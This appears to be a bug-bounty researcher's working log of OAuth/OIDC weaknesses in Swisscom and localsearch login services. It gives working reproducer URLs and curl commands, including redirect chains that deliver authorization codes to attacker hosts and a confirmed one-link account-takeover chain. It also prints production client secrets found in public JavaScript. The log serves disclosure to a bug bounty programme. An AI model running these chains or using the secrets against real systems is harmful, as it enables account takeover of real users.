# OAUTHLEADS — Swisscom auth surface (Dec 2026)

## [2026-12-25 21:40] oidc.login.scl.swisscom.ch — CIBA /bc-authorize returns HTTP 500 on unauthenticated POST
- **Phase:** 7c
- **Confidence:** needs-follow-up
- **Chain potential:** 7c binding/race (needs own account + client); enumeration if error shape differs for real vs bogus login_hint
- **Why it matters:** an auth-server endpoint throwing unhandled exceptions on unauthenticated input is unhardened code on the identity boundary.
- **Reproducer:** `curl -X POST https://oidc.login.scl.swisscom.ch/bc-authorize -d 'client_id=mycloud&scope=openid&login_hint=qz-nonexistent@invalid.example&binding_message=test'`
- **Evidence:** `{"timestamp":"…","status":500,"error":"Internal Server Error","path":"/bc-authorize"}` (Spring Boot default error)
- **Next step:** characterize variants (done below); with your own SCL identifier as login_hint, compare error shape (enumeration) and whether a push is sent without client auth.

## [2026-12-25 21:40] auth.prod.mdl.swisscom.ch — discovery advertises endpoints that are not routed
- **Phase:** 1 / 7b
- **Confidence:** confirmed (config inconsistency, not exploitable alone)
- **Why it matters:** `device_authorization_endpoint`, `end_session_endpoint` (/connect/logout) return 404 "Requested route does not exist" → stale/misconfigured AS metadata; signals a less-maintained deployment.
- **Evidence:** POST /oauth2/device_authorization → 404 route error; GET /connect/logout → 404.
- **Next step:** none unless other mdl endpoints misbehave.

## [2026-12-25 21:40] mycloud broker → bwsso SCL login — `SNA` query-param injection (client side)
- **Phase:** 3 / 5a
- **Confidence:** confirmed primitive (code), impact needs-follow-up (server behaviour)
- **Why it matters:** fragment param `SNA` is DOMPurify'd (HTML) then concatenated UNENCODED into `https://bwsso.login.scl.swisscom.ch/login?SNA=…&RURL=…` → attacker can inject extra/duplicate params (e.g. second `RURL=`) into the SCL login handoff from a link.
- **Reproducer:** `https://www.mycloud.swisscom.ch/broker/#login?SNA=x%26RURL%3Dhttps%3A%2F%2Fevil.example%26z%3D&RURL=https%3A%2F%2Fwww.mycloud.swisscom.ch%2F` → observe outgoing `/login?SNA=x&RURL=https://evil.example&z=&RURL=…`
- **Evidence:** broker/scripts_1797425395729.js: `e.push("SNA="+brokerService.login.SNA)` … `document.location.replace("{0}/login?{1}".storage_format(storageConfig.scl_login,e.join("&")))`
- **Next step (authenticated):** complete SCL login via that URL and see which RURL SCL honours (first/last) and whether validation is against an allowlist.

## [2026-12-25 21:40] identity.prod.mdl.swisscom.ch /login — auth_state is attacker-visible base64 JSON in RURL
- **Phase:** 5a
- **Confidence:** needs-follow-up
- **Why it matters:** `RURL=https://identity.prod.mdl.swisscom.ch/scl/callback/login?auth_state=<b64 {"id":"<flowid>","applicationType":"unknown"}>` — the flow id travels in a URL the attacker can mint; if the callback binds the resulting session to that id without a browser-bound cookie/state, a victim completing an attacker-minted flow = CSRF-linking / login-CSRF.
- **Next step (authenticated):** start a flow in profile A, complete it in profile B; check which account ends up logged in / linked.

## [2026-12-25 21:45] identity.prod.mdl.swisscom.ch /login — redirect_uri validated on HOST only; path/query/fragment free (client_id=mycloud)
- **Phase:** 3
- **Confidence:** confirmed (unauthenticated, clean accept/reject signal)
- **Chain potential:** 3 → code theft ATO if ANY allowed host has an open redirect or a code-leaking page (Phase 4); 5a if code not browser-bound
- **Why it matters:** the authorization boundary accepts `redirect_uri` = any https URL on the allowlisted hosts (`www.mycloud.swisscom.ch`, `www.mycloud.ch`, `login.mycloud.swisscom.ch`, `desktop/transfer/referral.mycloud.ch`) with arbitrary path/query/fragment (`/broker/`, `/login/../x`, `..%2F`, `?next=https://evil.example`, `#@evil.example`, `:443`, `/LOGIN`), so the post-login `?code=` lands wherever the attacker points on those hosts.
- **Reproducer:**
  ```
  GET https://identity.prod.mdl.swisscom.ch/login?client_id=mycloud&response_type=code&scope=openid&state=s1&redirect_uri=https%3A%2F%2Fwww.mycloud.swisscom.ch%2Fbroker%2F%3Fnext%3Dhttps%3A%2F%2Fevil.example
  -> 302 https://bwsso.login.scl.swisscom.ch/checklogin?SNA=mycloud&RURL=https%3A%2F%2Fidentity.prod.mdl.swisscom.ch%2Fscl%2Fcallback%2Flogin%3Fauth_state%3D…   (ACCEPT)
  GET …&redirect_uri=https%3A%2F%2Fevil.example%2Flogin  -> 302 https://www.mycloud.swisscom.ch/broker/r/error   (REJECT)
  ```
- **Evidence:** 23-payload matrix: ACCEPT for every path/query/fragment/port/path-case mutation on allowed hosts; REJECT for host-suffix, `@`-userinfo, `http:`, host-case.
- **Next step:** (unauth) find an open redirect / Referer-leaking page on an allowed host (hunt in progress); (auth, your session) complete a login with the mutated redirect_uri and capture where `code` is delivered and whether `/login?code=` is browser-bound (replay the code from a second profile → ATO).

> Correction 21:48 — the "open redirect via ?redirect=/next=/RURL=" hits on www.mycloud.swisscom.ch/login and www.mycloud.ch were FALSE POSITIVES: a 301 trailing-slash / host canonicalization that preserves the query string; Location host unchanged. No server-side open redirect found via common params on the allowed hosts. The chain still needs a code-leaking/redirecting path on an allowed host (or a takeover-able subdomain if the allowlist is suffix-based — testing).

## [2026-12-25 22:05] www.swisscom.ch — CONFIRMED unauthenticated open redirect on the OIDC callback (`/portal-services/return-from-oidc?state=`)
- **Phase:** 3 (callback) / 5a
- **Confidence:** confirmed (headless Chromium: top-level navigation to https://evil.invalid/pwned with no code)
- **Chain potential:** phishing via the login flow (attacker-crafted authorize link with `state=//evil…` → victim logs in → lands on attacker); XSS if the F5 `javascript:` filter is ever bypassed (tokens are in localStorage on this origin)
- **Why it matters:** the auth callback trusts `state` as a navigation target without origin validation and navigates in `finally` regardless of success.
- **Reproducer:** `https://www.swisscom.ch/portal-services/return-from-oidc?state=%2F%2Fevil.invalid%2Fpwned` (also `%5C%5Cevil.invalid%2F`, `https%3A%2F%2Fevil.invalid%2Fx`)
- **Evidence:** index.js L96-97 `redirectLocation = url.searchParams.get("state") || "/"`; L120-122 `finally { … window.location.href = redirectLocation }`; console "Could not complete login Error: No code given"; Playwright: `TOP-LEVEL NAVIGATION TO ATTACKER HOST: https://evil.invalid/pwned (frame=main, navigation=true)`. Response header `Referrer-Policy: origin` (so a `?code=` would not leak via Referer).
- **Next step:** report as open redirect (medium). WAF blocks `javascript:` (18 encodings tried). 

## [2026-12-25 22:05] www.swisscom.ch — OAuth client secrets for the portal client embedded in public JS
- **Phase:** 1 / 5b
- **Confidence:** confirmed
- **Chain potential:** any leaked `code` for client 76f86bef… becomes tokens IF `/scel/uber_oauth/token` does not enforce PKCE (test needs a real code — your session)
- **Why it matters:** a confidential client's secret in frontend JS makes the client public; client authentication no longer protects code exchange.
- **Evidence:** return-from-oidc/index.js `CLIENTS = { prod:["76f86bef-4d97-452d-86fc-9e13c7813fbe","9e026b30008b48128df2dee3a6300bbd"], preprod:["94ad195c-…","ebb1ca4aaa4d44f0af201e0957fbcc38"], vega:[…], dev:[…] }`; token endpoint `/scel/uber_oauth/token` (template=uber).
- **Next step:** (your session) capture a portal code, POST to /scel/uber_oauth/token with client_id+secret and NO code_verifier → token = PKCE not enforced → code theft = ATO class.

## [2026-12-25 22:05] mycloud — code→token exchange is browser-unbound (POST identity/get-token with code only)
- **Phase:** 5b
- **Confidence:** confirmed (code), binding to identity cookie unknown
- **Chain potential:** identity's wildcard `*.mycloud.ch|*.mycloud.swisscom.ch` redirect_uri allowlist + wildcard DNS → any code-leaking page on those zones = ATO
- **Evidence:** login/scripts_1797425395729.js `_getTokenFromCode: POST storageConfig.identityUri+"get-token" data "grant_type=authorization_code&code=<code>"`; `_getTokenFromAuthCodeFlow: POST identityUri+"auth-code/bearer" data "code=<code>"`; tokens → localStorage; `_isValidURL` only checks `https:`+host.
- **Next step:** (your session) start login in profile A, capture `code` on /login/?code=…, replay `POST https://identity.prod.mdl.swisscom.ch/get-token` from profile B (no identity cookies). Tokens returned → unbound → ATO with any code leak.

## [2026-12-25 22:30] mycloud — access token in a JS-readable parent-domain cookie (`mycloud-login_token` on `.mycloud.swisscom.ch`)
- **Phase:** 4 / cross-ref js-client-security
- **Confidence:** confirmed (code); cookie flags to confirm in your session
- **Chain potential:** ANY XSS (DOM/stored/reflected) or token-reading gadget on ANY `*.mycloud.swisscom.ch` host (www, sub, widget, react, cdn, login + wildcard DNS) → `document.cookie` → `access_token` → full ATO on mycloud (storage, photos, identity). Also raises impact of the already-noted sharing-boundary stored-XSS tests to ATO.
- **Why it matters:** the token's trust boundary becomes the whole cookie domain instead of one origin; JS-set cookie can't be HttpOnly.
- **Evidence:** login/scripts_1797425395729.js: `Cookie.Set({key:storageEnvironment.storageKey_token /* "mycloud-login_token" */, value:JSON.stringify(tokenResult), expires, path:["/"], domain: l})` where `GetDomain(){ t=host.split("."); t.shift(); return "."+t.join(".") }` → `.mycloud.swisscom.ch`. Consumer: sub.mycloud.swisscom.ch chunk-5VENJGHZ.js `getTokenFromBrowser(){ getCookie("mycloud-login_token") → JSON.parse(decodeURIComponent(..)).access_token }`.
- **Reproducer (your session):** on www.mycloud.swisscom.ch after login: DevTools → Application → Cookies → `mycloud-login_token` (Domain `.mycloud.swisscom.ch`, HttpOnly=false). `document.cookie.includes("mycloud-login_token")` → true.
- **Next step:** this is the ATO sink. Every XSS candidate on the zone is now a crit: (a) sub.mycloud.swisscom.ch Angular app; (b) react.mycloud.swisscom.ch React webclient; (c) widget.mycloud.swisscom.ch; (d) cdn.mycloud.swisscom.ch if it serves user content inline; (e) www stored sinks already in AUTH_SESSION_TESTS §2.

## [2026-12-25 22:30] sub.mycloud.swisscom.ch — accepts `?token=` from the URL as the bearer for bootstrap "private" scope
- **Phase:** 4
- **Confidence:** confirmed (code)
- **Chain potential:** token fixation / self-XSS-class only unless the token is echoed or stored; low alone. Noted for completeness.
- **Evidence:** main-FWUAU7UJ.js `Oa(){ return new URLSearchParams(location.search).get("token") || Ee.getTokenFromBrowser() }` → `ka({token})` → bootstrap private.

## [2026-12-28 02:40] cap.app.localsearch.ch — open redirect strips only the first `code=` → completes the localsearch OIDC v2 code-theft chain
- **Phase:** 3 (redirect_uri looseness + open redirector → code theft), chained with 5b (no PKCE/client auth at exchange)
- **Confidence:** confirmed (every hop with marker codes, unauthenticated); final own-account login pending (RUN2_RESULTS.md §0 on the researcher's machine)
- **Chain potential:** full business-account ATO: `/v2/oidc/login?redirect_url=U` (any *.localsearch.ch URL) → AS → `/v2/oidc/callback` appends `code=C` to U → `cap…/oidc/clear-cookies?redirect=https://attacker/?x=1&code=first&code=C` → `302 https://attacker/?x=1&code=C` → `POST /v2/oidc/cookie {client_id,code,redirect_url}` (CORS *, no secret) → 24 h bearer
- **Why it matters:** the one hop that was missing on 2026-12-27 (91-host sweep negative) exists on a host found by vhost brute force of `*.app.localsearch.ch`; same module on claiming.localsearch.ch, cap.beta, claiming.beta.
- **Reproducer:**
  ```
  GET https://cap.app.localsearch.ch/oidc/clear-cookies?redirect=https%3A%2F%2Fmadd.click%2Fqz%3Fx%3D1&code=first&code=qzMARK  → 302 https://madd.click/qz?x=1&code=qzMARK
  GET https://oidc-client.app.localsearch.ch/v2/oidc/callback?redirect_url=<U>&code=qzMARK → 302 <U>&code=qzMARK
  GET https://oidc-client.app.localsearch.ch/v2/oidc/login?client_id=customer-apps&redirect_url=<U> → 302 auth.localsearch.ch/oauth/authorize?…redirect_uri=…callback?redirect_url=<U>
  ```
- **Evidence:** Location headers above (cloud, 2026-12-28, no cookies); exchange proven on own account 2026-12-27 (RESULTS.md §21d)
- **Next step:** one own-account login through the crafted link, exchange the received code at /v2/oidc/cookie, read /v2/oidc/user → file (draft: REPORT_LOCALSEARCH_DRAFT.md)

## [2026-12-28 02:10] identity.prod.mdl.swisscom.ch — redirect_uri allow-list also covers *.prod.mdl.swisscom.ch, *.transfer.mycloud.ch, *.desktop.mycloud.ch; identity's own /oidc/login is an accepted target
- **Phase:** 3
- **Confidence:** needs-follow-up (allow-list confirmed unauthenticated; post-login behaviour of `/oidc/login?redirect_uri=ext` needs a session)
- **Chain potential:** would make #10 (myCloud code-to-zone + unbound exchange) one-click if `/oidc/login`'s REDIRECT_URI cookie or `/init-login` ever forwards off-zone
- **Why it matters:** 50 prod.mdl microservice hosts and 34 mycloud zone hosts were hunted for a query-leaking page (negative); the identity host itself is the last untested target.
- **Reproducer:** `https://identity.prod.mdl.swisscom.ch/login?client_id=mycloud&response_type=code&scope=openid&state=qzR&redirect_uri=https%3A%2F%2Fidentity.prod.mdl.swisscom.ch%2Foidc%2Flogin%3Fredirect_uri%3Dhttps%3A%2F%2Fmadd.click%2Fqz` (login, record the chain)
- **Evidence:** `/oidc/login` → 302 `/oauth2/authorization/swisscom-login` + `Set-Cookie REDIRECT_URI=<b64 full URL>`; `/init-login` same allow-list
- **Next step:** one logged-in run (RUN2_RESULTS.md §2)

## [2026-12-28 12:15] localsearch OIDC v2 — chain CONFIRMED end to end on own account (one-link business ATO)
- **Phase:** 3 + 5b (redirect_url suffix match + open redirector on cap → code theft; exchange without client auth/PKCE/state; code replayable)
- **Confidence:** confirmed (victim side in own browser, attacker side from a cookie-less cloud container)
- **Chain potential:** complete — 24 h bearer for the victim's account, 13 backend audiences; same code exchanged twice
- **Why it matters:** first-party link, genuine login page, zero further interaction for logged-in victims
- **Reproducer:** `/v2/oidc/login?client_id=customer-apps&redirect_url=https://cap.app.localsearch.ch/oidc/clear-cookies?redirect=https://<attacker>/?x=1&code=first` → login → `<attacker>/?x=1&code=<C>` → `POST /v2/oidc/cookie {client_id,code,redirect_url}` → `/v2/oidc/user?client_id=customer-apps`
- **Evidence:** on the researcher's machine: `handoff_2026-12-25_auth/REPORT_LOCALSEARCH_FINAL.md`, `EVIDENCE_LOCALSEARCH_2026-12-28.md`, `cdp/ls_poc_1.log` (no tokens in this repo)
- **Next step:** researcher review, then submit as Critical to the Swisscom BBP
